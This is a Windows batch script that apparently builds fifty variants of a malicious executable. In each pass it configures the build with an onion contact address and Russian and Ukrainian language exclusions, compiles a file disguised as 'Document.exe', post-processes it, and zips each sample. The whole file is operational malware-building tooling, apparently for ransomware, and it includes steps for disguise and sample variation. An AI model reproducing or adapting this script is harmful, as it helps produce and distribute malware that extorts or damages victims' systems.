

rem run this script from developer command promt for VS2015

cd /D "%~dp0"

FOR /L %%G IN (1,1,50) DO ( 
"%~dp0bin\r_config.exe" -m -n -h -o -u -b LANG_RUSSIAN -b LANG_UKRAINIAN -k 600000 -u "my_onion_site.onion" "%~dp0r"
rem "%~dp0bin\IconRandomizer.exe" -r 10 "%~dp0r\Icon1.ico" "%~dp0r\11.ico"
echo %%G
del "%~dp0bin_r\Document.exe"
rem "%~dp0r\buid_r.bat" "%~dp0bin_r\%%G.exe"

rem "%~dp0bin\r_after_compile.exe" "%~dp0bin_r\%%G.exe" "%~dp0bin_r\%%G.exe"

"%~dp0r\buid_r.bat" "%~dp0bin_r\Document.exe"
"%~dp0bin\r_after_compile.exe" "%~dp0bin_r\Document.exe" "%~dp0bin_r\Document.exe"

powershell "Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory('%~dp0bin_r','%~dp0zip_r\%%G.zip')"

)


